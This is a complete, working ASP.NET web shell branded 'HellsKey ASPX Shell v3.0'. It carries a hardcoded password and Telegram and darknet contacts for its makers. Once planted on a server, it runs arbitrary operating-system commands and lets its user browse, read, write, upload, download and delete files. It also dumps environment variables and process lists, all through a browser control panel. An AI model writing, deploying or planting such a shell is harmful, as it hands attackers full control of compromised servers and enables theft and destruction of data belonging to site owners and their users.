<%@ Page Language="C#" CodePage="65001" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.Web" %>
<%@ Import Namespace="System.Collections.Generic" %>

<script runat="server">
const string PASS = "HellsKey@2026";
const string TEAM = "HellsKey ViP Official";
const string ADMIN = "@HellSkeyBreach07";
const string CHANNEL = "https://t.me/+Ef7j3CZRQkphNjUx";
const string DARKNET = "http://afnyji4umhft33ccikqiyiumlpsajwzlvkopdkqgny5pj2rvtkxxptqd.onion";
const string VERSION = "3.0";

bool IS_WIN { get { return Path.DirectorySeparatorChar == '\\'; } }
string SEP { get { return IS_WIN ? "\\" : "/"; } }
string ROOT { get { return IS_WIN ? "C:\\" : "/"; } }

string Exec(string cmd, int to) {
    try {
        var psi = new ProcessStartInfo(IS_WIN ? "cmd.exe" : "/bin/sh");
        psi.Arguments = (IS_WIN ? "/c " : "-c ") + "\"" + cmd.Replace("\"", "\\\"") + "\"";
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        psi.StandardOutputEncoding = Encoding.UTF8;
        psi.StandardErrorEncoding = Encoding.UTF8;
        var p = Process.Start(psi);
        string o1 = p.StandardOutput.ReadToEnd();
        string o2 = p.StandardError.ReadToEnd();
        p.WaitForExit(to);
        return o1 + o2;
    } catch (Exception ex) { return "ERR: " + ex.Message; }
}

string J(string s) {
    if (s == null) return "";
    var sb = new StringBuilder();
    foreach (char c in s) {
        if (c == '"' || c == '\\') { sb.Append('\\').Append(c); }
        else if (c == '\n') sb.Append("\\n");
        else if (c == '\r') sb.Append("\\r");
        else if (c == '\t') sb.Append("\\t");
        else if (c < 32) sb.Append(' ');
        else sb.Append(c);
    }
    return sb.ToString();
}

void Page_Load(object sender, EventArgs e) {
    try {
        Response.Cache.SetCacheability(System.Web.HttpCacheability.NoCache);
        Response.ContentType = "text/plain; charset=utf-8";

        if (Request["test"] == "1") {
            Response.Write("HKASPX_" + (Request["r"] ?? "TEST"));
            return;
        }
        if ((Request["p"] ?? "") != PASS) {
            Response.Write("AUTH_REQUIRED");
            return;
        }

        string a = Request["a"] ?? "";
        string c = Request["c"] ?? "";
        string d = Request["d"] ?? Request["ls"] ?? "";
        string f = Request["f"] ?? Request["read"] ?? "";

        if (a == "") {
            if (c != "") a = "cmd";
            else if (d != "") a = "ls";
            else if (f != "") a = "read";
            else a = "ui";
        }

        switch (a) {
            case "cmd": Cmd(); break;
            case "ls": LS(d); break;
            case "read": RD(f); break;
            case "write": WR(f); break;
            case "upload": UP(d); break;
            case "download": DL(f); break;
            case "delete": DEL(f); break;
            case "mkdir": MKDIR(d); break;
            case "info": INFO(); break;
            case "env": ENV(); break;
            case "ps": PS(); break;
            case "ui": UI(); break;
            default: Response.Write("OK"); break;
        }
    } catch (Exception ex) {
        Response.Write("FATAL: " + ex.Message);
    }
}

void Cmd() {
    Response.Write(Exec(Request["c"] ?? "", 30000));
}

void LS(string d) {
    if (string.IsNullOrEmpty(d)) d = ROOT;
    Response.ContentType = "application/json";
    var sb = new StringBuilder("[");
    bool first = true;
    try {
        if (d != ROOT) {
            string parent = Path.GetDirectoryName(d.TrimEnd(SEP[0])) ?? ROOT;
            sb.Append("{\"n\":\"..\",\"t\":\"d\",\"s\":0}");
            first = false;
        }
        foreach (string dir in Directory.GetDirectories(d)) {
            if (!first) sb.Append(","); first = false;
            sb.Append("{\"n\":\"" + J(Path.GetFileName(dir)) + "\",\"t\":\"d\",\"s\":0}");
        }
        foreach (string file in Directory.GetFiles(d)) {
            if (!first) sb.Append(","); first = false;
            long sz = 0;
            try { sz = new FileInfo(file).Length; } catch { }
            sb.Append("{\"n\":\"" + J(Path.GetFileName(file)) + "\",\"t\":\"f\",\"s\":" + sz + "}");
        }
    } catch (Exception ex) {
        sb.Append("]"); Response.Write("{\"error\":\"" + J(ex.Message) + "\"}"); return;
    }
    sb.Append("]");
    Response.Write(sb.ToString());
}

void RD(string f) {
    if (string.IsNullOrEmpty(f) || !File.Exists(f)) { Response.Write(""); return; }
    Response.Write(File.ReadAllText(f, Encoding.UTF8));
}

void WR(string f) {
    if (string.IsNullOrEmpty(f)) { Response.Write("NO_FILE"); return; }
    string body = new StreamReader(Request.InputStream, Encoding.UTF8).ReadToEnd();
    File.WriteAllText(f, body, Encoding.UTF8);
    Response.Write("OK");
}

void UP(string d) {
    if (string.IsNullOrEmpty(d)) d = ROOT;
    if (Request.Files.Count == 0) { Response.Write("NO_FILE"); return; }
    int n = 0;
    var names = new List<string>();
    foreach (string key in Request.Files.AllKeys) {
        var fh = Request.Files[key];
        if (fh != null && fh.ContentLength > 0) {
            string name = Path.GetFileName(fh.FileName);
            string dest = Path.Combine(d, name);
            fh.SaveAs(dest);
            names.Add(name);
            n++;
        }
    }
    Response.Write("OK:" + n + ":" + string.Join(",", names.ToArray()));
}

void DL(string f) {
    if (string.IsNullOrEmpty(f) || !File.Exists(f)) {
        Response.StatusCode = 404; Response.Write("NOT_FOUND"); return;
    }
    try {
        var fi = new FileInfo(f);
        Response.ContentType = "application/octet-stream";
        Response.AddHeader("Content-Disposition", "attachment; filename=\"" + Path.GetFileName(f) + "\"");
        Response.AddHeader("Content-Length", fi.Length.ToString());
        using (var fs = File.OpenRead(f)) {
            byte[] buf = new byte[65536];
            int n;
            while ((n = fs.Read(buf, 0, buf.Length)) > 0) {
                Response.OutputStream.Write(buf, 0, n);
            }
        }
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

void DEL(string f) {
    if (string.IsNullOrEmpty(f)) { Response.Write("NO_FILE"); return; }
    try {
        if (Directory.Exists(f)) Directory.Delete(f, true);
        else if (File.Exists(f)) File.Delete(f);
        else { Response.Write("NOT_FOUND"); return; }
        Response.Write("OK");
    } catch (Exception ex) { Response.Write("ERR: " + ex.Message); }
}

void MKDIR(string d) {
    if (string.IsNullOrEmpty(d)) { Response.Write("NO_DIR"); return; }
    Directory.CreateDirectory(d);
    Response.Write("OK");
}

void INFO() {
    var sb = new StringBuilder();
    sb.AppendLine("=== HELLSKEY ASPX v" + VERSION + " ===");
    sb.AppendLine("OS          : " + (IS_WIN ? "Windows" : "Linux"));
    sb.AppendLine("MachineName : " + Environment.MachineName);
    sb.AppendLine("UserName    : " + Environment.UserName);
    sb.AppendLine("CWD         : " + Environment.CurrentDirectory);
    sb.AppendLine("CLR         : " + Environment.Version);
    sb.AppendLine("Processors  : " + Environment.ProcessorCount);
    sb.AppendLine("---");
    sb.AppendLine(Exec("id; uname -a; hostname", 5000));
    Response.Write(sb.ToString());
}

void ENV() {
    var sb = new StringBuilder();
    var env = Environment.GetEnvironmentVariables();
    foreach (string k in env.Keys) sb.AppendLine(k + "=" + env[k]);
    Response.Write(sb.ToString());
}

void PS() {
    Response.Write(Exec(IS_WIN ? "tasklist /FO TABLE" : "ps aux", 5000));
}

void UI() {
    Response.ContentType = "text/html; charset=utf-8";
    string p = PASS;
    Response.Write(@"<!DOCTYPE html>
<html><head><meta charset='utf-8'><title>HellsKey Shell v3.0</title>
<style>
body{background:#000;color:#00ff88;font-family:Consolas,monospace;padding:20px;font-size:13px}
h1{color:#2899f5;margin:0}
h2{color:#ff6ec7;font-size:14px;margin:5px 0}
a{color:#00d9ff}
input,textarea{background:#000;border:1px solid #444;color:#00d9ff;padding:8px;font-family:Consolas,monospace;font-size:13px}
button{background:#0078d4;color:#fff;border:0;padding:8px 16px;cursor:pointer;font-family:Consolas,monospace;font-size:12px;font-weight:bold}
button:hover{background:#2899f5}
pre{background:#000;border:1px solid #222;padding:10px;overflow:auto;max-height:400px;color:#00ff88}
.row{margin:10px 0;display:flex;gap:6px;align-items:center}
.row input{flex:1}
.footer{margin-top:20px;padding:10px;border-top:1px solid #333;text-align:center;color:#666;font-size:11px}
.footer a{color:#ff6ec7;text-decoration:none}
</style></head><body>
<h1>HELLSKEY ASPX SHELL v" + VERSION + @"</h1>
<h2>Team: " + TEAM + @" | Admin: " + ADMIN + @"</h2>
<p style='font-size:11px;color:#888'>Channel: <a href='" + CHANNEL + @"'>Telegram</a> | Darknet: " + DARKNET + @"</p>
<hr>
<div class='row'>
<input id='cmd' placeholder='Enter command...'><button onclick='run()'>RUN</button>
</div>
<div class='row'>
<input id='path' value='/'><button onclick='ls()'>LS</button>
<button onclick='mkdir()'>MKDIR</button>
</div>
<div class='row'>
<input id='fpath' placeholder='/path/to/file'><button onclick='rd()'>READ</button>
<button onclick='dl()'>GET</button>
<button onclick='del()'>DEL</button>
</div>
<div class='row'>
<input type='file' id='upfile' multiple><button onclick='up()'>UPLOAD</button>
</div>
<pre id='out'>Ready. Enter a command or use file manager.</pre>
<script>
var P='" + p + @"';
function api(q,cb){
  var x=new XMLHttpRequest();
  x.open('GET','?p='+P+'&'+q,true);
  x.onload=function(){cb(x.responseText)};
  x.send();
}
function run(){
  var c=document.getElementById('cmd').value;
  if(!c)return;
  document.getElementById('out').textContent='Running...';
  api('c='+encodeURIComponent(c),function(t){document.getElementById('out').textContent=t||'(no output)'});
}
function ls(){
  var d=document.getElementById('path').value;
  api('d='+encodeURIComponent(d),function(t){
    try{
      var arr=JSON.parse(t);
      var h='=== '+d+' ===\n\n';
      arr.forEach(function(x){
        if(x.error){h+='ERROR: '+x.error;return;}
        h+=(x.t=='d'?'[DIR] ':'      ')+x.n+(x.s?'  ('+x.s+' bytes)':'')+'\n';
      });
      document.getElementById('out').textContent=h;
    }catch(e){document.getElementById('out').textContent=t}
  });
}
function rd(){
  var f=document.getElementById('fpath').value;
  api('f='+encodeURIComponent(f),function(t){document.getElementById('out').textContent=t||'(empty)'});
}
function dl(){
  var f=document.getElementById('fpath').value;
  if(!f)return;
  location='?p='+P+'&a=download&f='+encodeURIComponent(f);
}
function del(){
  var f=document.getElementById('fpath').value;
  if(!f||!confirm('Delete '+f+'?'))return;
  api('a=delete&f='+encodeURIComponent(f),function(t){document.getElementById('out').textContent=t;if(t=='OK')ls()});
}
function mkdir(){
  var d=document.getElementById('path').value;
  var n=prompt('New directory name:');
  if(!n)return;
  var full=(d.endsWith('/')?d:d+'/')+n;
  api('a=mkdir&d='+encodeURIComponent(full),function(t){document.getElementById('out').textContent=t;ls()});
}
function up(){
  var files=document.getElementById('upfile').files;
  if(!files.length){alert('Select files');return;}
  var d=document.getElementById('path').value;
  var fd=new FormData();
  for(var i=0;i<files.length;i++)fd.append('f'+i,files[i]);
  var x=new XMLHttpRequest();
  x.open('POST','?p='+P+'&a=upload&d='+encodeURIComponent(d),true);
  x.onload=function(){document.getElementById('out').textContent=x.responseText;ls()};
  x.send(fd);
}
</script>
<div class='footer'>
<a href='https://t.me/HellSkeyBreach07'>" + ADMIN + @"</a> | " + TEAM + @" | v" + VERSION + @"
</div>
</body></html>");
}
</script>
